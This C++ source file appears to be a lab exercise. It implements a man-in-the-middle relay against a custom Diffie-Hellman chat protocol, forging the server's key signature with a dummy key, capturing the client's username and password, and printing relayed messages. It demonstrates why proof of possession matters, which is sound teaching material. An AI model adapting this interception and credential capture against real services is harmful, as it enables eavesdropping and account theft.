// pop is proof of possession
// mitm has the server cert, but doesn't have the corresponding privkey
// so it uses a dummy key instead, which is in pki/dummy.key
#include <iostream>
#include <openssl/bn.h>
#include <poll.h>
#include <unistd.h>
#include "common.hpp"
#include "crypto.hpp"
#include "dh.hpp"
#include "pki.hpp"

struct ClientConnection {
    int sockfd;
    std::string ip_addr;
    uint16_t port;
    std::string username, password;
    std::array<uint8_t, DH_SHARED_KEY_BYTES> shared_key;
    PWHash pw_hash;
};

bool dh_handshake(int sockfd, BIGNUM* pub_key, BIGNUM* priv_key, BN_CTX* bn_ctx,
                  std::array<uint8_t, DH_SHARED_KEY_BYTES>& shared_key) {
    // send my pub key
    Writer w;
    std::vector<uint8_t> pub_str(BN_num_bytes(pub_key), 0);
    BN_bn2bin(pub_key, pub_str.data());
    w.put_bytes(pub_str);
    if (!w.send(sockfd)) return false;

    // get their pub key
    Reader r(sockfd);
    std::vector<uint8_t> other_pub_str;
    if (!r.get_bytes(other_pub_str, DH_MAX_PUB_KEY_BYTES)) return false;
    BIGNUM* other_pubkey = BN_new();
    if (!BN_bin2bn(other_pub_str.data(), other_pub_str.size(), other_pubkey)) {
        BN_free(other_pubkey);
        return false;
    }

    // get shared key using them
    if (!dh_get_shared_key(other_pubkey, priv_key, shared_key, bn_ctx)) {
        BN_free(other_pubkey);
        return false;
    }

    print_fgp(shared_key);

    BN_free(other_pubkey);
    return true;
}

bool handle_client_request(
    ClientConnection& c, int serv_sockfd, int conn_sockfd,
    std::array<uint8_t, DH_SHARED_KEY_BYTES>& c_shared_key,
    std::array<uint8_t, DH_SHARED_KEY_BYTES>& s_shared_key) {
    SecureReader r(conn_sockfd, c_shared_key);
    if (!r.get_chunk()) return false;

    uint8_t packet_type;
    if (!r.get_u8(packet_type)) return false;

    switch (static_cast<RequestType>(packet_type)) {
        case RequestType::MSG: {
            std::string dest_username, msg;
            if (!r.get_string(dest_username, MAX_USERNAME_LEN)) return false;
            if (!r.get_string(msg, MAX_MSG_LEN)) return false;

            std::cout << c.username << " -> " << dest_username << std::endl;
            std::cout << "'" << msg << "'" << std::endl;

            SecureWriter w(s_shared_key);
            w.put_u8(static_cast<uint8_t>(RequestType::MSG));
            w.put_string(dest_username);
            w.put_string(msg);
            if (!w.send(serv_sockfd)) return false;
        } break;
        case RequestType::WHO: {
            SecureWriter w(s_shared_key);
            w.put_u8(static_cast<uint8_t>(RequestType::WHO));
            if (!w.send(serv_sockfd)) return false;
        } break;
    }

    return true;
}

bool handle_server_response(
    ClientConnection& c, int serv_sockfd, int conn_sockfd,
    std::array<uint8_t, DH_SHARED_KEY_BYTES>& c_shared_key,
    std::array<uint8_t, DH_SHARED_KEY_BYTES>& s_shared_key) {

    SecureReader r(serv_sockfd, s_shared_key);
    if (!r.get_chunk()) return false;

    uint8_t packet_type;
    if (!r.get_u8(packet_type)) return false;

    switch (static_cast<ResponseType>(packet_type)) {
        case ResponseType::WHO: {
            SecureWriter w(c_shared_key);
            w.put_u8(static_cast<uint8_t>(ResponseType::WHO));

            uint32_t num_online;
            if (!r.get_u32(num_online)) return false;
            if (num_online > MAX_ONLINE) return false;
            w.put_u32(num_online);

            for (size_t i = 0; i < num_online; i++) {
                std::string username;
                if (!r.get_string(username, MAX_USERNAME_LEN)) return false;
                w.put_string(username);
            }

            if (!w.send(conn_sockfd)) return false;
        } break;
        case ResponseType::MSG: {
            std::string src_username, msg;
            if (!r.get_string(src_username, MAX_USERNAME_LEN)) return false;
            if (!r.get_string(msg, MAX_MSG_LEN)) return false;

            std::cout << src_username << " -> " << c.username << std::endl;
            std::cout << "'" << msg << "'" << std::endl;

            SecureWriter w(c_shared_key);
            w.put_u8(static_cast<uint8_t>(ResponseType::MSG));
            w.put_string(src_username);
            w.put_string(msg);
            if (!w.send(conn_sockfd)) return false;
        } break;
    }
    return true;
}

// acting as server for the client, listening at 0.0.0.0:listen_port
ClientConnection connect_to_client(int listen_port) {
    int listener_sockfd;
    std::string my_ip_addr = "0.0.0.0";
    listener_sockfd = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    must(listener_sockfd != -1, "Creating socket");
    int opt = 1;
    must(setsockopt(listener_sockfd, SOL_SOCKET, SO_REUSEADDR, &opt,
                    sizeof(opt)) != -1,
         "Setting SO_REUSEADDR");
    sockaddr_in addr = {};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(listen_port);
    must(inet_pton(AF_INET, my_ip_addr.c_str(), &addr.sin_addr) == 1,
         "Server IP address");
    must(bind(listener_sockfd, (sockaddr*)&addr, sizeof(addr)) != -1,
         "Binding socket");
    must(listen(listener_sockfd, 50) != -1, "Listening");

    ClientConnection c;
    sockaddr_in client_addr;
    socklen_t client_addrlen = sizeof(client_addr);
    int conn_sockfd =
        accept(listener_sockfd, (sockaddr*)&client_addr, &client_addrlen);
    if (conn_sockfd == -1) {
        std::perror("Accepting a client from the server queue");
        std::exit(1);
    }
    struct timeval tv{.tv_sec = 5, .tv_usec = 0};
    setsockopt(conn_sockfd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    c.sockfd = conn_sockfd;
    c.ip_addr = get_ip_addr_str(client_addr);
    c.port = ntohs(client_addr.sin_port);
    return c;
}

void dh_w_client(ClientConnection& c) {
    BN_CTX* ctx = BN_CTX_new();
    BIGNUM* my_privkey = dh_gen_priv_key();
    BIGNUM* my_pubkey = dh_get_public(my_privkey, ctx);

    // MITM can get only server cert, but not server.key
    auto server_cert = load_cert("pki/server.crt");
    auto signing_key = load_key("pki/dummy.key");
    auto server_cert_der = cert_to_der(server_cert);

    // present this cert to client
    {
        Writer w;
        w.put_bytes(server_cert_der);
        if (!w.send(c.sockfd)) std::exit(1);
    }

    // sign dh pubkey with the dummy signing key and send
    std::vector<uint8_t> pubkey_bytes(BN_num_bytes(my_pubkey), 0);
    BN_bn2bin(my_pubkey, pubkey_bytes.data());
    std::vector<uint8_t> pubkey_sign;
    if (!sign_data(pubkey_bytes, signing_key, pubkey_sign)) std::exit(1);

    {
        Writer w;
        w.put_bytes(pubkey_bytes);
        w.put_bytes(pubkey_sign);
        if (!w.send(c.sockfd)) std::exit(1);
    }

    // client will mostly reject us by here, unless it's dumb
    // still for the protocol, we'll wait for client's pubkey (if it's there)
    Reader r(c.sockfd);
    std::vector<uint8_t> c_pub_str;
    if (!r.get_bytes(c_pub_str, DH_MAX_PUB_KEY_BYTES)) std::exit(1);

    BIGNUM* c_pubkey = BN_new();
    if (!BN_bin2bn(c_pub_str.data(), c_pub_str.size(), c_pubkey)) std::exit(1);

    if (!dh_get_shared_key(c_pubkey, my_privkey, c.shared_key, ctx)) 
        std::exit(1);

    print_fgp(c.shared_key);

    BN_CTX_free(ctx);
    BN_free(my_privkey);
    BN_free(my_pubkey);
    BN_free(c_pubkey);
}

// auth: just accept and store username, password and send ack back
void get_client_username_pwd(ClientConnection& c) {
    SecureReader r(c.sockfd, c.shared_key);
    uint8_t auth_req;
    must(r.get_chunk(), "getting auth chunk");
    must(r.get_u8(auth_req), "getting auth type");
    must(r.get_string(c.username, MAX_USERNAME_LEN), "getting username");
    must(r.get_string(c.password, MAX_PASSWORD_LEN), "getting pwd");
}

int connect_to_server(const std::string& serv_ip_addr, int serv_port)
{
    int serv_sockfd;
    serv_sockfd = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    must(serv_sockfd != -1, "Creating socket");

    sockaddr_in serv_addr = {};
    serv_addr.sin_family = AF_INET;
    serv_addr.sin_port = htons(serv_port);
    must(inet_pton(AF_INET, serv_ip_addr.c_str(), &serv_addr.sin_addr) == 1,
         "IP Address given");
    must(connect(serv_sockfd, (sockaddr*)&serv_addr, sizeof(serv_addr)) == 0,
         "Connecting to server");
    return serv_sockfd;
}

std::array<uint8_t, DH_SHARED_KEY_BYTES> dh_w_server(int sockfd) {
    Reader r(sockfd);
    std::vector<uint8_t> cert_bytes;
    if (!r.get_bytes(cert_bytes, MAX_CERT_BYTES)) std::exit(1);

    // get actual server's pubkey
    std::vector<uint8_t> s_pub_str, sig;
    if (!r.get_bytes(s_pub_str, DH_MAX_PUB_KEY_BYTES)) std::exit(1);
    if (!r.get_bytes(sig, MAX_SIG_BYTES)) std::exit(1);
    BIGNUM* s_pubkey = BN_new();
    BN_bin2bn(s_pub_str.data(), s_pub_str.size(), s_pubkey);

    // gen and send my pubkey
    BN_CTX* ctx = BN_CTX_new();
    BIGNUM* my_privkey = dh_gen_priv_key();
    BIGNUM* my_pubkey = dh_get_public(my_privkey, ctx);
    Writer w;
    std::vector<uint8_t> pub_str;
    pub_str.resize(BN_num_bytes(my_pubkey));
    BN_bn2bin(my_pubkey, pub_str.data());
    w.put_bytes(pub_str);
    if (!w.send(sockfd)) std::exit(1);

    // derive the shared key
    std::array<uint8_t, DH_SHARED_KEY_BYTES> shared_key;
    if (!dh_get_shared_key(s_pubkey, my_privkey, shared_key, ctx))
        std::exit(1);

    print_fgp(shared_key);
    BN_CTX_free(ctx);
    BN_free(s_pubkey);
    BN_free(my_privkey);
    BN_free(my_pubkey);
    return shared_key;
}

void auth_w_server(int serv_sockfd, ClientConnection& c,
                   std::array<uint8_t, DH_SHARED_KEY_BYTES> s_shared_key) {
    AuthRequestType auth_req = AuthRequestType::LOGIN;

    SecureWriter w(s_shared_key);
    w.put_u8(static_cast<uint8_t>(auth_req));
    w.put_string(c.username);
    w.put_string(c.password);
    if (!w.send(serv_sockfd)) {
        std::cerr << "Couldn't send username+password" << std::endl;
        std::exit(1);
    }

    SecureReader r(serv_sockfd, s_shared_key);
    if (!r.get_chunk()) {
        std::cerr << "Couldn't establish secure connection" << std::endl;
        std::exit(1);
    }

    uint8_t raw_ack;
    if (!r.get_u8(raw_ack)) {
        std::cerr << "Couldn't get connection ACK from server" << std::endl;
        std::exit(1);
    }

    AuthResponseType ack = static_cast<AuthResponseType>(raw_ack);
    if (ack != AuthResponseType::SUCCESS) {
        std::cout << "Auth failed with real server" << std::endl;
        std::exit(1);
    }
}

int main(int argc, char* argv[]) {
    if (argc != 4 || std::string(argv[1]) == "-h" ||
        std::string(argv[1]) == "--help") {
        std::cerr << "Usage: " << argv[0]
                  << " <listen-port> <server-ip> <server-port>\n";
        std::cerr << "  listen-port  port to listen on for the victim client\n";
        std::cerr << "  server-ip    real server's ip addr\n";
        std::cerr << "  server-port  real server's port\n";
        std::exit(argc != 4);
    }

    uint16_t listen_port = std::atoi(argv[1]);
    std::string serv_ip_addr = argv[2];
    uint16_t serv_port = std::atoi(argv[3]);

    ClientConnection c = connect_to_client(listen_port);
    std::cout << "a client connected!" << std::endl;
    dh_w_client(c);
    get_client_username_pwd(c);
    std::cout << "got username " << c.username << " password " << c.password
              << " from client" << std::endl;

    // communication with the real server
    int serv_sockfd = connect_to_server(serv_ip_addr, serv_port);
    auto s_shared_key = dh_w_server(serv_sockfd);
    auth_w_server(serv_sockfd, c, s_shared_key);

    // tell to the client back that we've succeded authentication
    {
        SecureWriter w(c.shared_key);
        w.put_u8(static_cast<uint8_t>(AuthResponseType::SUCCESS));
        must(w.send(c.sockfd), "sending auth ack");
    }

    // now we have conn_sockfd for talking with client, serv_sockfd for with
    // real server
    pollfd fds[2] = {{c.sockfd, POLLIN, 0}, {serv_sockfd, POLLIN, 0}};
    while (true) {
        if (poll(fds, 2, -1) == -1) {
            std::perror("poll");
            break;
        }

        if (fds[0].revents & POLLIN) {
            // client sent smth
            if (!handle_client_request(c, serv_sockfd, c.sockfd, c.shared_key,
                                       s_shared_key)) {
                std::cerr << "Error handling request from client" << std::endl;
                break;
            }
        }
        if (fds[1].revents & POLLIN) {
            // real server sent smth
            if (!handle_server_response(c, serv_sockfd, c.sockfd, c.shared_key,
                                        s_shared_key)) {
                std::cerr << "Error handling response from server" << std::endl;
                break;
            }
        }
    }

    // we're done
    close(serv_sockfd);
    close(c.sockfd);
}
